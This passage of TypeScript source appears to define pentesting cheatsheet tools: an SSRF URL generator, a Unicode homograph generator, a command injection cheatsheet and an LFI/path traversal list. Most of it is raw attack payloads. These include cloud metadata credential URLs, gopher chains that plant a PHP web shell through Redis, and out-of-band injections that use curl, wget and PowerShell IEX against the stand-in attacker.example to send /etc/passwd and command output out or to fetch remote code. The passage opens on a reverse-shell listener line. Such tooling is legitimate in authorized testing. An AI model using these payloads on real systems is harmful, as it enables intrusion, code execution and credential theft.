                    { label: 'Listener', value: `nc -lvnp ${port}` },
                ],
            });
        }, { label: 'Reverse Shell' }),
    },

    // =================SSRF URL GENERATOR=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'ssrf-url-generator',
        name: 'SSRF URL Generator',
        description: 'Generate SSRF test URLs including localhost bypasses and cloud metadata (for authorized testing)',
        category: 'security',
        keywords: ['ssrf', 'server-side', 'request', 'forgery', 'localhost', 'metadata', 'aws', 'gcp'],
        recipeCompatible: false,
        inputs: [
            {
                name: 'type',
                type: 'select',
                label: 'URL Type',
                defaultValue: 'localhost',
                options: [
                    { label: 'Localhost Bypasses', value: 'localhost' },
                    { label: 'Cloud Metadata', value: 'cloud' },
                    { label: 'Internal Networks', value: 'internal' },
                    { label: 'DNS Rebinding / Allow-list Bypass', value: 'dns' },
                    { label: 'URL Parser Confusion', value: 'parser' },
                    { label: 'Gopher Chains', value: 'gopher' },
                    { label: 'Protocol Smuggling', value: 'protocol' },
                    { label: 'All Types', value: 'all' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const type = S(inputs.type, 'localhost');

            const localhostUrls = [
                'http://127.0.0.1',
                'http://localhost',
                'http://127.1',
                'http://0.0.0.0',
                'http://0',
                'http://[::1]',
                'http://[0:0:0:0:0:0:0:1]',
                'http://localhost.localdomain',
                'http://127.0.0.1.nip.io',
                'http://127.0.0.1.xip.io',
                'http://127.0.0.1.sslip.io',
                'http://localtest.me',
                'http://2130706433', // Decimal IP
                'http://0x7f000001', // Hex IP
                'http://017700000001', // Octal IP
                'http://0x7f.0x0.0x0.0x1',
                'http://127.0.1',
                'http://127.1.1.1',
                'http://127.0.0.1:80',
                'http://127.0.0.1:443',
                'http://127.0.0.1:22',
                'http://127.0.0.1:3306',
                'http://[::ffff:127.0.0.1]',
                'http://[::ffff:7f00:1]',
                'http://localhost:8080',
                'http://localhost:3000',
                'http://127.0.0.1%00.example.com',
                'http://127.0.0.1#@example.com',
                'http://example.com@127.0.0.1',
                'http://example.com%2f@127.0.0.1',
                'http://127.0.0.1\\@example.com',
            ];

            const cloudSections: CheatsheetSection[] = [
                {
                    title: 'AWS',
                    items: [
                        'http://169.254.169.254/latest/meta-data/',
                        'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
                        'http://169.254.169.254/latest/user-data/',
                        'http://169.254.169.254/latest/dynamic/instance-identity/document',
                        'http://169.254.169.254/latest/meta-data/local-ipv4',
                        'http://169.254.169.254/latest/meta-data/placement/availability-zone',
                        'http://169.254.170.2/v2/credentials/',
                        'http://[fd00:ec2::254]/latest/meta-data/',
                    ],
                },
                {
                    title: 'GCP',
                    items: [
                        'http://metadata.google.internal/computeMetadata/v1/',
                        'http://169.254.169.254/computeMetadata/v1/',
                        'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
                        'http://metadata.google.internal/computeMetadata/v1/project/project-id',
                    ],
                },
                {
                    title: 'Azure',
                    items: [
                        'http://169.254.169.254/metadata/instance?api-version=2021-02-01',
                        'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/',
                    ],
                },
                {
                    title: 'DigitalOcean',
                    items: ['http://169.254.169.254/metadata/v1/', 'http://169.254.169.254/metadata/v1/id'],
                },
                {
                    title: 'Alibaba Cloud',
                    items: ['http://100.100.100.200/latest/meta-data/', 'http://100.100.100.200/latest/meta-data/ram/security-credentials/'],
                },
                {
                    title: 'Oracle Cloud',
                    items: ['http://192.0.0.192/latest/', 'http://192.0.0.192/latest/meta-data/'],
                },
                {
                    title: 'Kubernetes',
                    items: [
                        'https://kubernetes.default.svc/api/v1/namespaces/default/secrets',
                        'http://kubernetes.default.svc/api/v1/namespaces/default/pods',
                        'https://kubernetes.default.svc/api/v1/namespaces/kube-system/secrets',
                        'http://127.0.0.1:10255/pods',
                        'http://127.0.0.1:10250/pods',
                    ],
                },
                {
                    title: 'Docker / ECS',
                    items: [
                        'http://169.254.170.2/v2/credentials/',
                        'http://127.0.0.1:2375/containers/json',
                        'http://127.0.0.1:2376/containers/json',
                        'http://unix:/var/run/docker.sock:/containers/json',
                    ],
                },
            ];

            const internalUrls = [
                'http://10.0.0.1',
                'http://172.16.0.1',
                'http://192.168.0.1',
                'http://192.168.1.1',
                'http://intranet',
                'http://internal',
                'http://corp',
                'http://10.0.0.1:8080',
                'http://10.0.0.1:22',
                'http://10.0.0.1:6379',
                'http://10.0.0.1:9200',
                'http://10.0.0.1:27017',
                'http://172.17.0.1',
                'http://172.17.0.1:2375',
                'http://192.168.1.1:80',
                'http://127.0.0.1:8500/v1/catalog/services',
                'http://127.0.0.1:8200/v1/secret',
                'http://127.0.0.1:2379/version',
                'http://127.0.0.1:9090',
            ];

            const dnsUrls = [
                'http://127.0.0.1.nip.io',
                'http://127.0.0.1.sslip.io',
                'http://localtest.me',
                'http://lvh.me',
                'http://vcap.me',
                'http://127.0.0.1.nip.io:8080',
                'http://spoofed.127.0.0.1.nip.io',
                'http://A.127.0.0.1.1time.127.0.0.1.rbndr.us',
                'http://make-127.0.0.1-rr.1u.ms',
                'http://7f000001.1u.ms',
                'http://127.0.0.1.1time.1u.ms',
                'http://example.com.127.0.0.1.nip.io',
                'http://attacker.example#@127.0.0.1',
                'http://127.0.0.1.attacker.example',
            ];

            const parserUrls = [
                'http://127.0.0.1@example.com',
                'http://example.com@127.0.0.1',
                'http://example.com#@127.0.0.1',
                'http://127.0.0.1?@example.com',
                'http://127.0.0.1%23@example.com',
                'http://127.0.0.1%00.example.com',
                'http://127.0.0.1%2f@example.com',
                'http://127.0.0.1\\@example.com',
                'http://example.com\\@127.0.0.1',
                'http://127.0.0.1:80@example.com',
                'http://[::1]@example.com',
                'http://127.0.0.1:80#@example.com',
                'http://127.0.0.1%09.example.com',
                'http://127.0.0.1%0d%0a.example.com',
                'http://0177.0.0.1',
                'http://0x7f.1',
                'http://127.1.0.1',
                'http://①②⑦.⓪.⓪.①',
            ];

            const gopherSections: CheatsheetSection[] = [
                {
                    title: 'Redis',
                    items: [
                        'gopher://127.0.0.1:6379/_INFO',
                        'gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html',
                        'gopher://127.0.0.1:6379/_SET%20x%20%22%3C%3Fphp%20system(%24_GET%5Bc%5D)%3B%3F%3E%22',
                        'gopher://127.0.0.1:6379/_CONFIG%20SET%20dbfilename%20shell.php',
                        'gopher://127.0.0.1:6379/_SAVE',
                        'gopher://127.0.0.1:6379/_SLAVEOF%20attacker.example%206379',
                    ],
                },
                {
                    title: 'MySQL',
                    items: [
                        'gopher://127.0.0.1:3306/_%a4%00%00%01%85%a6%ff%01%00%00%00%01%21%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%72%6f%6f%74%00%00',
                    ],
                },
                {
                    title: 'FastCGI / PHP-FPM',
                    items: [
                        'gopher://127.0.0.1:9000/_%01%01%00%01%00%08%00%00%00%01%00%00%00%00%00%00%01%04%00%01%00%F6%06%00%0F%10SERVER_SOFTWAREgo%2Ffcgi%2F%0A%0BREMOTE_ADDR127.0.0.1%0F%08SERVER_PROTOCOLHTTP%2F1.1',
                    ],
                },
                {
                    title: 'SMTP / Other',
                    items: [
                        'gopher://127.0.0.1:25/_HELO%20attacker.example%0D%0AMAIL%20FROM%3A%3Cattacker%40example.com%3E%0D%0ARCPT%20TO%3A%3Cvictim%40example.com%3E%0D%0ADATA%0D%0ASubject%3A%20SSRF%0D%0A%0D%0Ahello%0D%0A.%0D%0AQUIT%0D%0A',
                        'gopher://127.0.0.1:11211/_stats',
                        'gopher://127.0.0.1:9200/_search',
                    ],
                },
            ];

            const protocolUrls = [
                'file:///etc/passwd',
                'file:///c:/windows/win.ini',
                'file:///proc/self/environ',
                'file:///var/www/html/index.php',
                'dict://localhost:11211/stat',
                'dict://localhost:6379/INFO',
                'gopher://localhost:6379/_INFO',
                'ldap://localhost:389',
                'ftp://localhost:21',
                'http://localhost:22',
                'netdoc:///etc/passwd',
                'jar:http://localhost:8080/x.jar!/',
                'phar:///tmp/x.phar',
                'expect://id',
            ];

            const typeLabels: Record<string, string> = {
                localhost: 'Localhost Bypasses',
                cloud: 'Cloud Metadata',
                internal: 'Internal Networks',
                dns: 'DNS Rebinding / Allow-list Bypass',
                parser: 'URL Parser Confusion',
                gopher: 'Gopher Chains',
                protocol: 'Protocol Smuggling',
                all: 'All Types',
            };

            const sections: CheatsheetSection[] = [];
            if (type === 'localhost' || type === 'all') sections.push({ title: 'Localhost Bypasses', items: localhostUrls });
            if (type === 'cloud' || type === 'all') sections.push(...cloudSections);
            if (type === 'internal' || type === 'all') sections.push({ title: 'Internal Networks', items: internalUrls });
            if (type === 'dns' || type === 'all') sections.push({ title: 'DNS Rebinding / Allow-list Bypass', items: dnsUrls });
            if (type === 'parser' || type === 'all') sections.push({ title: 'URL Parser Confusion', items: parserUrls });
            if (type === 'gopher' || type === 'all') sections.push(...gopherSections);
            if (type === 'protocol' || type === 'all') sections.push({ title: 'Protocol Smuggling', items: protocolUrls });

            return cheatsheetResult('SSRF URL Generator', sections, {
                context: [{ label: 'URL Type', value: typeLabels[type] ?? type }],
            });
        }, { label: 'SSRF URLs' }),
    },

    // =================UNICODE CONFUSABLES=================
    {
        primaryInput: 'text', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'unicode-confusables',
        name: 'Unicode Confusables',
        description: 'Generate lookalike Unicode characters for homograph attacks (for awareness/testing)',
        category: 'security',
        keywords: ['unicode', 'confusables', 'homograph', 'idn', 'punycode', 'lookalike', 'phishing'],
        recipeCompatible: false,
        inputs: [
            { name: 'text', type: 'text', label: 'Input Text', placeholder: 'apple.com', required: true },
        ],
        execute: async (inputs) => wrapTool(() => {
            const text = S(inputs.text);

            const confusables: Record<string, string[]> = {
                'a': ['а', 'ɑ', 'α', 'ạ', 'ą', 'ä', 'à', 'á', 'â', 'ã', '⍺', 'ａ', '𝐚', '𝖆'],
                'b': ['Ь', 'ḅ', 'ɓ', 'β', 'Ь', 'ｂ', '𝐛', '𝖇'],
                'c': ['с', 'ϲ', 'ċ', 'ç', 'ĉ', 'ᴄ', 'ｃ', '𝐜', '𝖈'],
                'd': ['ԁ', 'ḍ', 'ɗ', 'ⅾ', 'ｄ', '𝐝', '𝖉'],
                'e': ['е', 'ẹ', 'ė', 'ę', 'ë', 'è', 'é', 'ê', 'ε', 'ｅ', '𝐞', '𝖊'],
                'f': ['ғ', 'ḟ', 'ｆ', '𝐟', '𝖋'],
                'g': ['ɡ', 'ġ', 'ǵ', 'ց', 'ｇ', '𝐠', '𝖌'],
                'h': ['һ', 'ḥ', 'ĥ', 'հ', 'ｈ', '𝐡', '𝖍'],
                'i': ['і', 'ı', 'ị', 'ì', 'í', 'î', 'ï', 'ι', 'ⅰ', 'ｉ', '𝐢', '𝖎'],
                'j': ['ј', 'ĵ', 'ϳ', 'ｊ', '𝐣', '𝖏'],
                'k': ['κ', 'ḳ', 'ķ', 'к', 'ｋ', '𝐤', '𝖐'],
                'l': ['ӏ', 'ḷ', 'ł', 'ļ', 'ⅼ', 'ｌ', '𝐥', '𝖑'],
                'm': ['ṃ', 'ḿ', 'м', 'ｍ', '𝐦', '𝖒'],
                'n': ['ո', 'ṇ', 'ñ', 'ń', 'п', 'ｎ', '𝐧', '𝖓'],
                'o': ['о', 'ο', 'ọ', 'ö', 'ò', 'ó', 'ô', 'õ', 'ø', 'օ', 'ⲟ', 'ｏ', '𝐨', '𝖔'],
                'p': ['р', 'ρ', 'ṗ', 'ｐ', '𝐩', '𝖕'],
                'q': ['ԛ', 'ɋ', 'ｑ', '𝐪', '𝖖'],
                'r': ['г', 'ṛ', 'ŕ', 'ｒ', '𝐫', '𝖗'],
                's': ['ѕ', 'ṣ', 'ś', 'š', 'ꜱ', 'ｓ', '𝐬', '𝖘'],
                't': ['τ', 'ṭ', 'ť', 'т', 'ｔ', '𝐭', '𝖙'],
                'u': ['υ', 'ụ', 'ü', 'ù', 'ú', 'û', 'ս', 'ｕ', '𝐮', '𝖚'],
                'v': ['ν', 'ṿ', 'ѵ', 'ｖ', '𝐯', '𝖛'],
                'w': ['ԝ', 'ẉ', 'ŵ', 'ԝ', 'ｗ', '𝐰', '𝖜'],
                'x': ['х', 'ẋ', 'χ', 'ｘ', '𝐱', '𝖝'],
                'y': ['у', 'ý', 'ÿ', 'ŷ', 'ү', 'ｙ', '𝐲', '𝖞'],
                'z': ['ż', 'ź', 'ž', 'ᴢ', 'ｚ', '𝐳', '𝖟'],
                '0': ['٠', '۰', '０', '𝟎', '𝟘'],
                '1': ['١', '۱', '１', '𝟏', '𝟙', 'ⅼ'],
                '2': ['٢', '۲', '２', '𝟐', '𝟚'],
                '3': ['٣', '۳', '３', '𝟑', '𝟛'],
                '4': ['٤', '۴', '４', '𝟒', '𝟜'],
                '5': ['٥', '۵', '５', '𝟓', '𝟝'],
                '6': ['٦', '۶', '６', '𝟔', '𝟞'],
                '7': ['٧', '۷', '７', '𝟕', '𝟟'],
                '8': ['٨', '۸', '８', '𝟖', '𝟠'],
                '9': ['٩', '۹', '９', '𝟗', '𝟡'],
                '.': ['․', '。', '．', '٠'],
                '-': ['‐', '‑', '–', '—', '−', '﹣'],
                '_': ['＿', '‗', '⁀'],
                '/': ['／', '⁄', '∕'],
                ':': ['：', '∶', '꞉'],
                '@': ['＠', 'ⓐ', 'ⓐ'],
            };

            const variants: string[] = [];
            for (let v = 0; v < 5; v++) {
                let variant = '';
                for (const char of text.toLowerCase()) {
                    const lookalikes = confusables[char];
                    if (lookalikes && Math.random() > 0.5) {
                        variant += lookalikes[Math.floor(Math.random() * lookalikes.length)];
                    } else {
                        variant += char;
                    }
                }
                variants.push(variant);
            }

            const mappings: string[] = [];
            for (const char of new Set(text.toLowerCase())) {
                const lookalikes = confusables[char];
                if (lookalikes) {
                    mappings.push(`${char} -> ${lookalikes.slice(0, 6).join(' ')}`);
                }
            }

            // Approximate skeleton: fold every known lookalike back to its ASCII base.
            const reverseMap = new Map<string, string>();
            for (const [ascii, lookalikes] of Object.entries(confusables)) {
                for (const lookalike of lookalikes) reverseMap.set(lookalike, ascii);
            }
            const skeleton = Array.from(text).map((char) => reverseMap.get(char) ?? char).join('');

            // Punycode / IDN conversion via the URL parser (browsers normalize IDN hosts).
            const punycodeLines: string[] = [];
            try {
                const host = new URL(`http://${text}`).hostname;
                punycodeLines.push(`A-label (punycode): ${host}`);
                if (host !== text.toLowerCase()) punycodeLines.push(`U-label (unicode): ${text}`);
                punycodeLines.push(`Note: browsers display the U-label but resolve the A-label.`);
            } catch {
                punycodeLines.push('Input is not a valid hostname for punycode conversion.');
            }

            const zeroWidth = [
                'U+200B ZERO WIDTH SPACE',
                'U+200C ZERO WIDTH NON-JOINER',
                'U+200D ZERO WIDTH JOINER',
                'U+2060 WORD JOINER',
                'U+FEFF ZERO WIDTH NO-BREAK SPACE (BOM)',
                'U+180E MONGOLIAN VOWEL SEPARATOR',
                'U+00AD SOFT HYPHEN',
                'U+034F COMBINING GRAPHEME JOINER',
            ];

            const bidiControls = [
                'U+202A LEFT-TO-RIGHT EMBEDDING',
                'U+202B RIGHT-TO-LEFT EMBEDDING',
                'U+202C POP DIRECTIONAL FORMATTING',
                'U+202D LEFT-TO-RIGHT OVERRIDE',
                'U+202E RIGHT-TO-LEFT OVERRIDE',
                'U+2066 LEFT-TO-RIGHT ISOLATE',
                'U+2067 RIGHT-TO-LEFT ISOLATE',
                'U+2068 FIRST STRONG ISOLATE',
                'U+2069 POP DIRECTIONAL ISOLATE',
            ];

            const scriptRanges: Array<{ name: string; re: RegExp }> = [
                { name: 'Latin', re: /[A-Za-z\u00C0-\u024F]/ },
                { name: 'Cyrillic', re: /[\u0400-\u04FF]/ },
                { name: 'Greek', re: /[\u0370-\u03FF]/ },
                { name: 'Arabic', re: /[\u0600-\u06FF]/ },
                { name: 'Hebrew', re: /[\u0590-\u05FF]/ },
                { name: 'Armenian', re: /[\u0530-\u058F]/ },
                { name: 'Fullwidth', re: /[\uFF00-\uFFEF]/ },
            ];
            const present = scriptRanges.filter(({ re }) => re.test(text)).map(({ name }) => name);
            const detection = [
                `Scripts detected: ${present.length > 0 ? present.join(', ') : 'none'}`,
                present.length > 1 ? 'Mixed-script input — a common homograph/phishing signal.' : 'Single-script input.',
                `Contains invisible characters: ${/[\u200B-\u200F\u2060\uFEFF\u00AD]/.test(text) ? 'yes' : 'no'}`,
                `Contains bidi controls: ${/[\u202A-\u202E\u2066-\u2069]/.test(text) ? 'yes' : 'no'}`,
                'Defense: compare the A-label (xn--) form, enforce script restrictions, and normalize with NFKC before checks.',
            ];

            return cheatsheetResult('Unicode Confusables', [
                { title: 'Lookalike Variants', items: variants },
                { title: 'Character Mappings', items: mappings },
                { title: 'Approximate Skeleton', items: [skeleton] },
                { title: 'Punycode / IDN', items: punycodeLines },
                { title: 'Zero-Width & Invisible Characters', items: zeroWidth },
                { title: 'Bidirectional Control Characters', items: bidiControls },
                { title: 'Detection Notes', items: detection },
            ], {
                context: [{ label: 'Original', value: text }],
            });
        }, { label: 'Unicode Confusables' }),
    },

    // =================COMMAND INJECTION=================
    {
        primaryInput: 'command', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'command-injection-cheatsheet',
        name: 'Command Injection Cheatsheet',
        description: 'OS command injection payloads for Linux/Windows (for authorized testing)',
        category: 'security',
        keywords: ['command', 'injection', 'os', 'rce', 'shell', 'linux', 'windows', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'os',
                type: 'select',
                label: 'Target OS',
                defaultValue: 'linux',
                options: [
                    { label: 'Linux/Unix', value: 'linux' },
                    { label: 'Windows', value: 'windows' },
                    { label: 'Both', value: 'both' },
                ],
            },
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'basic',
                options: [
                    { label: 'Basic Separators', value: 'basic' },
                    { label: 'Blind / Time-Based', value: 'blind' },
                    { label: 'Out-of-Band (OOB)', value: 'oob' },
                    { label: 'Argument Injection', value: 'argument' },
                    { label: 'Filter Bypass', value: 'filter' },
                    { label: 'Encoded Variants', value: 'encoded' },
                    { label: 'All Categories', value: 'all' },
                ],
            },
            { name: 'command', type: 'text', label: 'Command to Inject', placeholder: 'id', defaultValue: 'id' },
        ],
        execute: async (inputs) => wrapTool(() => {
            const os = S(inputs.os, 'linux');
            const category = S(inputs.category, 'basic');
            const cmd = S(inputs.command) || 'id';
            const winCmd = os === 'windows' || os === 'both' ? 'whoami' : cmd;

            const linuxPayloads = [
                `; ${cmd}`,
                `| ${cmd}`,
                `|| ${cmd}`,
                `& ${cmd}`,
                `&& ${cmd}`,
                `\`${cmd}\``,
                `$(${cmd})`,
                `\n${cmd}`,
                `%0a${cmd}`,
                `%0d%0a${cmd}`,
                `{${cmd},}`,
                `$((${cmd}))`,
                `;${cmd};`,
                `|${cmd}|`,
                `&&${cmd}&&`,
                `${cmd}\n`,
                `; ${cmd} #`,
                `; ${cmd} &`,
                `; ${cmd} |`,
                `%0d%0a${cmd}%0d%0a`,
            ];

            const windowsPayloads = [
                `& ${winCmd}`,
                `&& ${winCmd}`,
                `| ${winCmd}`,
                `|| ${winCmd}`,
                `%0a${winCmd}`,
                `\n${winCmd}`,
                `\`${winCmd}\``,
                `$(${winCmd})`,
                `&${winCmd}`,
                `&&${winCmd}&&`,
                `; ${winCmd}`,
                `%0d%0a${winCmd}`,
                `| ${winCmd} &`,
                `& ${winCmd} &`,
            ];

            const blindPayloads = os === 'windows'
                ? [
                    '& timeout 5',
                    '& ping -n 6 127.0.0.1',
                    '& ping -n 6 attacker.example',
                    '| timeout 5',
                    '&& timeout 5',
                    '& powershell -c "Start-Sleep 5"',
                ]
                : [
                    '; sleep 5',
                    '| sleep 5',
                    '|| sleep 5',
                    '&& sleep 5',
                    '$(sleep 5)',
                    '`sleep 5`',
                    '; sleep 5 #',
                    '; ping -c 6 127.0.0.1',
                    '; ping -c 6 attacker.example',
                    '; sleep${IFS}5',
                    '; /bin/sleep 5',
                    '; timeout 5',
                ];

            const oobPayloads = [
                `; curl http://attacker.example/$(whoami)`,
                `; curl http://attacker.example/?x=$(${cmd})`,
                `; wget http://attacker.example/$(whoami)`,
                `; nslookup $(whoami).attacker.example`,
                `; dig $(whoami).attacker.example`,
                `| curl http://attacker.example/ -d @/etc/passwd`,
                `; curl -X POST http://attacker.example/ --data "$(${cmd})"`,
                `& powershell -c "IEX(IWR http://attacker.example/a.ps1)"`,
                `& certutil -urlcache -f http://attacker.example/x x`,
                `& nslookup %USERNAME%.attacker.example`,
                `& curl http://attacker.example/%USERNAME%`,
            ];

            const argumentPayloads = [
                '--help',
                '-h',
                '-o /tmp/out',
                '--output=/tmp/out',
                '-f /etc/passwd',
                '--file /etc/passwd',
                '--config /etc/passwd',
                '--log=/var/www/html/s.php',
                '--upload-pack=id',
                '--receive-pack=id',
                '--exec=id',
                '-oProxyCommand=id',
                '--checkpoint-action=exec=id',
                '--use-compress-program=id',
                '--to-command=id',
                '--template=id',
            ];

            const filterPayloads = os === 'windows'
                ? [
                    'who^ami',
                    'c^a^t C:\\Windows\\win.ini',
                    '"who"ami',
                    'who"am"i',
                    '%COMSPEC% /c whoami',
                    'cmd /c whoami',
                    'whoami%0a',
                    'whoami%09',
                    'w^h^o^a^m^i',
                    '& whoami',
                ]
                : [
                    'cat${IFS}/etc/passwd',
                    'cat$IFS/etc/passwd',
                    'cat</etc/passwd',
                    'cat$@/etc/passwd',
                    '${PATH:0:1}etc${PATH:0:1}passwd',
                    'c\\at /etc/passwd',
                    '"c"a"t" /etc/passwd',
                    "c'a't /etc/passwd",
                    '/???/??t /etc/passwd',
                    '/bin/c?t /etc/passwd',
                    '$\\x63\\x61\\x74 /etc/passwd',
                    '$(printf "\\x63\\x61\\x74") /etc/passwd',
                    ';{cat,/etc/passwd}',
                    'cat%09/etc/passwd',
                    'cat%0a/etc/passwd',
                    'c\\\nat /etc/passwd',
                ];

            const encodedPayloads = [
                '%3B%20id',
                '%253B%2520id',
                '%26%26%20id',
                '%7C%20id',
                '%60id%60',
                '%24%28id%29',
                ';%20id',
                '%0Aid',
                'aWA=|base64 -d|sh',
                'echo aWQK|base64 -d|bash',
                '$(echo aWQ=|base64 -d)',
                '`echo aWQ=|base64 -d`',
                ';eval $(echo aWQ=|base64 -d)',
            ];

            const osLabels: Record<string, string> = {
                linux: 'Linux/Unix',
                windows: 'Windows',
                both: 'Both',
            };
            const categoryLabels: Record<string, string> = {
                basic: 'Basic Separators',
                blind: 'Blind / Time-Based',
                oob: 'Out-of-Band (OOB)',
                argument: 'Argument Injection',
                filter: 'Filter Bypass',
                encoded: 'Encoded Variants',
                all: 'All Categories',
            };

            const sections: CheatsheetSection[] = [];
            const want = (key: string) => category === key || category === 'all';
            if (want('basic')) {
                if (os === 'linux' || os === 'both') sections.push({ title: 'Linux Payloads', description: `Command: ${cmd}`, items: linuxPayloads });
                if (os === 'windows' || os === 'both') sections.push({ title: 'Windows Payloads', description: `Command: ${winCmd}`, items: windowsPayloads });
            }
            if (want('blind')) sections.push({ title: 'Blind / Time-Based', items: blindPayloads });
            if (want('oob')) sections.push({ title: 'Out-of-Band (OOB)', items: oobPayloads });
            if (want('argument')) sections.push({ title: 'Argument Injection', items: argumentPayloads });
            if (want('filter')) sections.push({ title: 'Filter Bypass', items: filterPayloads });
            if (want('encoded')) sections.push({ title: 'Encoded Variants', items: encodedPayloads });

            const note = [
                'Common bypass techniques:',
                '• Use URL encoding: %26 instead of &',
                '• Use whitespace alternatives: ${IFS}, $IFS, {,}',
                '• Use quotes: "c"a"t" instead of cat',
                '• Use wildcards: /b?n/c?t instead of /bin/cat',
                '• Use variable expansion: ${PATH:0:1} for a slash',
            ].join('\n');

            return cheatsheetResult('Command Injection Cheatsheet', sections, {
                context: [
                    { label: 'Target OS', value: osLabels[os] ?? os },
                    { label: 'Category', value: categoryLabels[category] ?? category },
                ],
                note,
            });
        }, { label: 'Cmd Injection' }),
    },

    // =================LFI / PATH TRAVERSAL=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'lfi-path-traversal',
        name: 'LFI/Path Traversal Cheatsheet',
        description: 'Local File Inclusion and path traversal payloads (for authorized testing)',
        category: 'security',
        keywords: ['lfi', 'path', 'traversal', 'directory', 'file', 'inclusion', 'dot-dot-slash'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'os',
                type: 'select',
                label: 'Target OS',
                defaultValue: 'linux',
                options: [
                    { label: 'Linux/Unix', value: 'linux' },
                    { label: 'Windows', value: 'windows' },
                    { label: 'Both', value: 'both' },
                ],
            },
            { name: 'depth', type: 'number', label: 'Traversal Depth', defaultValue: 5, min: 1, max: 15, validation: { required: true, type: 'number', min: 1, max: 15 } },
        ],
        execute: async (inputs) => wrapTool(() => {
            const os = S(inputs.os, 'linux');
            const depth = N(inputs.depth, 5);
            const dots = '../'.repeat(depth);
            const winDots = '..\\\\'.repeat(depth);

            const linuxFiles = [
                '/etc/passwd', '/etc/shadow', '/etc/group', '/etc/hosts',
                '/etc/hostname', '/etc/issue', '/etc/motd', '/etc/mysql/my.cnf',
                '/etc/apache2/apache2.conf', '/etc/nginx/nginx.conf',
                '/etc/ssh/sshd_config', '/etc/crontab', '/etc/fstab',
                '/etc/php.ini', '/etc/php/apache2/php.ini', '/etc/php/7.4/apache2/php.ini',
                '/etc/resolv.conf', '/etc/os-release', '/etc/environment', '/etc/shells',
                '/proc/self/environ', '/proc/self/cmdline', '/proc/self/fd/0',
                '/proc/self/fd/1', '/proc/self/fd/2', '/proc/self/status', '/proc/self/maps',
                '/proc/version', '/proc/net/tcp', '/proc/net/route', '/proc/mounts',
                '/proc/sched_debug', '/proc/net/arp',
                '/var/log/apache2/access.log', '/var/log/apache2/error.log',
                '/var/log/httpd/access_log', '/var/log/nginx/access.log', '/var/log/nginx/error.log',
                '/var/log/auth.log', '/var/log/syslog', '/var/log/mail.log',
                '/var/log/vsftpd.log', '/var/log/sshd.log', '/var/log/wtmp',
                '/var/www/html/index.php', '/var/www/html/.htaccess', '/var/www/html/config.php',
                '/root/.bash_history', '/root/.ssh/id_rsa', '/root/.ssh/authorized_keys',
                '/home/user/.bash_history', '/home/user/.ssh/id_rsa', '/home/user/.ssh/authorized_keys',
                '/home/user/.zsh_history', '/home/user/.config/',
                '/tmp/sess_<PHPSESSID>', '/var/lib/php/sessions/sess_<PHPSESSID>',
                '/usr/local/lib/php/pearcmd.php', '/usr/share/php/pearcmd.php',
            ];
            const windowsFiles = [
                'windows/win.ini', 'windows/system.ini', 'boot.ini',
                'windows/system32/drivers/etc/hosts', 'windows/system32/config/sam',
                'windows/system32/config/system', 'windows/system32/config/software',
                'windows/system32/config/security', 'windows/system32/config/default',
                'windows/repair/sam', 'windows/repair/system',
                'windows/php.ini', 'windows/my.cnf', 'windows/my.ini',
                'windows/system32/inetsrv/config/applicationHost.config',
                'windows/system32/license.rtf', 'windows/win.ini',
                'windows/debug/NetSetup.log', 'windows/iis.log',
                'inetpub/wwwroot/web.config', 'inetpub/logs/logfiles',
                'inetpub/logs/LogFiles/W3SVC1/', 'inetpub/wwwroot/global.asax',
                'program files/apache group/apache/conf/httpd.conf',
                'program files (x86)/apache group/apache/conf/httpd.conf',
                'xampp/apache/conf/httpd.conf', 'xampp/php/php.ini',
                'xampp/mysql/bin/my.ini', 'xampp/htdocs/index.php',
                'users/administrator/ntuser.dat',
                'users/administrator/appdata/roaming/microsoft/windows/powershell/psreadline/consolehost_history.txt',
            ];

            const osLabels: Record<string, string> = {
                linux: 'Linux/Unix',
                windows: 'Windows',
                both: 'Both',
            };
            const sections: CheatsheetSection[] = [];

            if (os === 'linux' || os === 'both') {
                sections.push(
                    {
                        title: 'Linux Target Files',
                        description: `Traversal depth: ${depth}`,
                        items: linuxFiles.slice(0, 24).map(f => `${dots}${f}`),
                    },
                    {
                        title: 'URL Encoding',
                        items: [
                            `${dots.replace(/\.\./g, '%2e%2e').replace(/\//g, '%2f')}etc/passwd`,
                            `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd`,
                            `..%2f..%2f..%2fetc%2fpasswd`,
                            `%2e%2e/%2e%2e/%2e%2e/etc/passwd`,
                        ],
                    },
                    {
                        title: 'Double URL Encoding',
                        items: [
                            `..%252f..%252f..%252fetc/passwd`,
                            `%252e%252e%252f%252e%252e%252fetc%252fpasswd`,
                            `..%255c..%255c..%255cetc/passwd (backslash)`,
                        ],
                    },
                    {
                        title: 'Null Byte Injection',
                        items: [
                            `../../../etc/passwd%00`,
                            `../../../etc/passwd%00.jpg`,
                            `../../../etc/passwd%00.php`,
                            `..%00/..%00/..%00/etc/passwd`,
                        ],
                    },
                    {
                        title: 'Unicode/UTF-8 Encoding',
                        items: [
                            `..%c0%af..%c0%afetc/passwd (overlong /)`,
                            `..%c1%9c..%c1%9cetc/passwd (overlong \\)`,
                            `..%c0%2f..%c0%2fetc/passwd`,
                            `%uff0e%uff0e%u2215etc/passwd (fullwidth)`,
                            `..%u2216..%u2216etc/passwd`,
                        ],
                    },
                    {
                        title: 'Path Truncation',
                        items: [
                            `../../../etc/passwd....................[256+ chars]`,
                            `../../../etc/passwd/./././././.[repeat]`,
                        ],
                    },
                    {
                        title: 'Filter Bypass',
                        items: [
                            `....//....//....//etc/passwd`,
                            `..../..../..../etc/passwd`,
                            `....\\\\....\\\\....\\\\etc/passwd`,
                            `..///////../////..////etc/passwd`,
                            `..\\..\\.\\..\\..\\etc\\passwd`,
                        ],
                    },
                    {
                        title: 'PHP Wrappers',
                        items: [
                            `php://filter/convert.base64-encode/resource=/etc/passwd`,
